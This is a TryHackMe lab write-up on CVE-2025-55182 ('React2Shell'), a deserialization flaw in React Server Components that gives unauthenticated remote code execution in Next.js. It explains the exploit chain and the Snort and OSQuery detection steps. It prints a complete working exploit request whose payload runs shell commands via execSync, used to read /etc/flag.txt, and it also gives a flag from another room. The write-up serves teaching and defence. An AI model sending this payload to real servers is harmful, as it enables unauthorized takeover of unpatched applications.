# React2Shell: CVE-2025-55182

![43 React2Shell: CVE-2025-55182](../assets/react2shellcve202555182.jpg)

- **Room:** https://tryhackme.com/room/react2shellcve202555182
- **Difficulty:** Not stated on the room page
- **Type:** Recent Threats module — guided theory on a critical RCE plus hands-on exploitation of a vulnerable Next.js app on a deployed machine (port 3000)
- **Creator:** Not stated on the room page
- **Official description:** "Explore the CVE-2025-55182 vulnerability in React server components."

## Learning objectives

- Understand React Server Components (RSC) and the React Flight protocol
- Understand how unsafe deserialization in `requireModule` lets an attacker walk the prototype chain
- Analyse the three-stage React2Shell exploitation chain and a real proof-of-concept request
- Exploit CVE-2025-55182 hands-on with Burp Suite to run commands and read a flag
- Detect React2Shell attacks with network signatures (Snort) and endpoint checks (OSQuery)

## Tools used

TryHackMe AttackBox or your own machine over OpenVPN, Burp Suite (Repeater) to craft the malicious request, a web browser to view the target app at `http://MACHINE_IP:3000`, and Snort / OSQuery for the detection task

## Diagrams

### The React2Shell attack chain — from one HTTP request to remote code execution

```mermaid
flowchart TD
    A[POST / with Next-Action: x\nmultipart/form-data] --> B[Fake chunk\nthen: $1:__proto__:then\nstatus: resolved_model]
    B --> C[Prototype pollution\nChunk.prototype.then hijacked]
    C --> D[Blob handler abuse\n$B reference triggers\n_formData.get]
    D --> E[_formData.get replaced by\n$1:constructor:constructor\n= Function constructor]
    E --> F[_response._prefix carries JS\nprocess.mainModule.require\n'child_process'.execSync cmd]
    F --> G[Function malicious code\nruns on the server\nas the app user]
```

*Diagram: the exploit is a chain of three abuses — a fake chunk pollutes the prototype, a `$B` blob reference reaches the hijacked `_formData.get`, and the `_prefix` string is compiled by the `Function` constructor into a command. Diagram created for this writeup.*

### The Flight request and where detection catches it

```mermaid
flowchart LR
    subgraph Attacker["Attacker"]
        REQ[Malicious POST\nNext-Action header\nmultipart body]
    end
    subgraph Server["Vulnerable Next.js server"]
        DEC[decodeReply\nFlight deserializer]
        RSC[React Server Components\nreact-server-dom-webpack]
        CMD[execSync runs command\nid, ls /etc, cat flag]
    end
    subgraph Defender["Detection"]
        SN[Snort: Next-Action +\nmultipart + resolved_model\nor __proto__ keys]
        OQ[OSQuery: scan for\nreact-server-dom-* 19.0.0–19.2.0]
    end
    REQ --> DEC
    DEC --> RSC
    RSC --> CMD
    REQ -.-> SN
    RSC -.-> OQ
```

*Diagram: the same request the server trusts is what detection looks for — the `Next-Action` header plus suspicious Flight keys on the wire, and vulnerable package versions on the host. Diagram created for this writeup.*

## Methodology

Start the machine and confirm the app is up by visiting `http://MACHINE_IP:3000` in your browser.

### 1. Introduction — a CVSS 10.0 unauthenticated RCE

CVE-2025-55182, dubbed "React2Shell", is a critical vulnerability (CVSS 10.0) in React Server Components and frameworks that use them, notably Next.js with the App Router. A single crafted HTTP request gives unauthenticated remote code execution, because the server unsafely deserializes the React Flight payload. The fix is to update the vulnerable packages (`react-server-dom-webpack`, `react-server-dom-parcel`, `react-server-dom-turbopack` versions 19.0.0, 19.1.0, 19.1.1 and 19.2.0) to patched versions (19.0.1, 19.1.2, 19.2.1 or later).

**Answer — Task 1 (Introduction) has no graded question.**

### 2. Understanding React Server Components and the Flight Protocol

React Server Components render on the server for performance, and the server and client communicate through the **React Flight** protocol, which serializes component data into chunks. Flight uses `$`-prefixed markers for references between chunks: `$@` denotes a chunk (promise) reference and `$B` denotes a Blob reference. The vulnerability exists because the server-side deserializer follows these references without checking whether the requested property is a legitimate export — so an attacker-controlled reference can walk into internal objects.

**Answer — "What is the symbol that denotes a Blob reference?": `$B`**

### 3. The Core Vulnerability: Unsafe Deserialization

The flaw is an unsafe deserialization vulnerability in the `requireModule` function of the `react-server-dom-webpack` package. The code resolves module exports with bracket notation — `moduleExports[metadata[2]]` — without validating the property name. Because JavaScript property lookups walk the prototype chain, an attacker can request properties that were never exported, such as `.constructor`, and climb all the way to the global `Function` constructor, which compiles and runs arbitrary strings as code.

**Answer — Task 3 has no graded question.**

### 4. The Exploitation Chain: From Deserialization to Remote Code Execution

The exploit works in three stages:

1. **Creating a fake chunk:** the attacker builds a malicious object that references itself through its `then` property (`"then": "$1:__proto__:then"`), polluting `Chunk.prototype.then`.
2. **Exploiting the Blob handler:** a `$B` reference makes the deserializer call what it believes is `_formData.get` on the polluted object — but that property now points, via `$1:constructor:constructor`, to the `Function` constructor.
3. **Achieving code execution:** the payload — a Node.js `execSync` call — is placed in `_response._prefix`, so `Function` compiles and runs it on the server.

**Answer — Task 4 has no graded question.**

### 5. Analysing an Actual Proof-of-Concept

A real proof-of-concept is a raw HTTP POST to the app with a `Next-Action: x` header, which marks the request as a Server Function call and hands the body to React's Flight decoder. The body is `multipart/form-data` with three parts: the fake chunk object carrying the payload, a reference back to that object (`$@0`), and an empty array. The canonical published PoC (verified against the OX Security analysis) looks like this, running `calc` in the original demo:

```http
POST / HTTP/1.1
Host: MACHINE_IP:3000
Next-Action: x
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"process.mainModule.require('child_process').execSync('calc');","_formData":{"get":"$1:constructor:constructor"}}}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

The room's own variant (from the Malayke scanner the walkthrough uses) adds a third, empty-array part. The vulnerability is critical precisely because it works against default Next.js configurations and needs no authentication.

**Answer — Task 5 has no graded question.**

### 6. Exploitation — Burp Suite against the target VM

Open Burp Suite with a temporary project and confirm the app loads at `http://MACHINE_IP:3000`. Open a new Repeater tab and send the PoC request above, replacing the command in `_prefix` with `id` so the output comes back in the server's response (via the forced error digest):

```http
POST / HTTP/1.1
Host: MACHINE_IP:3000
Next-Action: x
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"process.mainModule.require('child_process').execSync('id');//","_formData":{"get":"$1:constructor:constructor"}}}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

The response reveals the app runs as the `ubuntu` user. Next, change the command to `ls /etc` — the listing shows `flag.txt` — then change it once more to `cat /etc/flag.txt` and read the flag from the response.

**Answer — "What is the name of the user running the vulnerable app?": `ubuntu`**

**Answer — "What is the flag in /etc?": Verify in lab — run `cat /etc/flag.txt` as above; no public walkthrough publishes the flag value (see the caveat note below).**

### 7. Detection

React2Shell attacks leave recognizable traces. On the network, look for the `Next-Action` header combined with a `multipart/form-data` body containing suspicious JSON keys such as `"status": "resolved_model"` or `"$1: __proto__ :then"` — the room provides a **Snort** rule for these signatures. On endpoints, an **OSQuery** snippet scans installed packages for vulnerable `react-server-dom-*` versions (19.0.0, 19.1.0, 19.1.1, 19.2.0).

**Answer — "I've read and am aware of the various elements that can be used to detect this vulnerability within my environment.": No answer needed — do-it / checkbox task.**

### 8. Conclusion

Only test with explicit permission. Many PoCs circulating online for this CVE are fake or broken — a valid one needs the specific vulnerable library versions (for example React 19.2.0 / Next.js 16.0.6). The mitigation is to run `npm audit` and upgrade to patched versions immediately, and to check the other rooms in the Recent Threats module.

**Answer — Task 8 has no graded question.**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Introduction — CVE-2025-55182 overview | No answer needed — reading task |
| 2 | What is the symbol that denotes a Blob reference? | `$B` |
| 3 | The Core Vulnerability: Unsafe Deserialization | No answer needed — reading task |
| 4 | The Exploitation Chain: From Deserialization to Remote Code Execution | No answer needed — reading task |
| 5 | Analysing an Actual Proof-of-Concept | No answer needed — reading task |
| 6 | What is the name of the user running the vulnerable app? | `ubuntu` |
| 7 | What is the flag in /etc? | Verify in lab — run `cat /etc/flag.txt` in the exploited app; the flag is per-deployment and no public walkthrough publishes its value |
| 8 | I've read and am aware of the various elements that can be used to detect this vulnerability within my environment. | No answer needed — do-it / checkbox task |
| 9 | Conclusion | No answer needed — reading task |

Note: only one public room-specific walkthrough exists for this room (DEV Community, farrosfr, 10 Dec 2025) — no CrackingStation or second room walkthrough was found, so the question list above follows that walkthrough against the official room's own 8-task structure, confirmed on the room page. The `ubuntu` answer is single-sourced from that walkthrough's screenshot. The `/etc/flag.txt` value is not published anywhere public: the DEV walkthrough prints it redacted as `THM{}` and the Medium exploitation article shows the flag only in a screenshot with no readable value, so no flag value is claimed here — it must be obtained in the lab, and it is per-deployment. The `$B` answer is corroborated beyond the walkthrough by the room's own teaching text and by independent technical analyses (OX Security, Hawk-Eye, motasem-notes) describing the `$B` blob-reference path. Difficulty and creator are not stated on the room page. The room page states the room is only available to Premium or Max subscribers (one article calls it free — the room page wins). Do not confuse this room with "Corp Website" from the TryHackMe Love at First Breach 2026 event: that is a different room that also exploits CVE-2025-55182, with different flags (`THM{R34c7_2_5h311_3xpl017}` user flag) and a different scenario (Romance & Co., user `daniel`, sudo python3 privilege escalation).

## Key takeaways

- React Server Components trust the Flight protocol's serialized references — a `$`-prefixed marker like `$B` is a pointer the server follows without asking whether the target is a legitimate export.
- The root cause is one missing check: `requireModule` uses `moduleExports[metadata[2]]` with no `hasOwnProperty` validation, so a property lookup walks the prototype chain straight to the `Function` constructor.
- The exploit chains three small abuses — a fake chunk (`$1:__proto__:then`), a hijacked blob handler (`_formData.get` → `constructor:constructor`), and a code string smuggled in `_response._prefix` — into unauthenticated RCE from a single POST.
- Output exfiltration is error-based: the command result comes back in the server's error digest, so no outbound connection from the target is needed to confirm execution.
- Detection is straightforward once you know the shape: `Next-Action` + `multipart/form-data` + keys like `"status": "resolved_model"` on the wire, and `react-server-dom-*` 19.0.0–19.2.0 on the host.
- A CVSS 10.0 in a default configuration is the worst kind of vulnerability — patching (19.0.1 / 19.1.2 / 19.2.1 or later) is the only fix, and many PoCs online are fake, so verify the library versions before trusting an exploit.
- Always test only with explicit permission — the room's conclusion stresses this, and the same request that teaches the flaw is a live attack anywhere else.

## Sources

- Official room: https://tryhackme.com/room/react2shellcve202555182
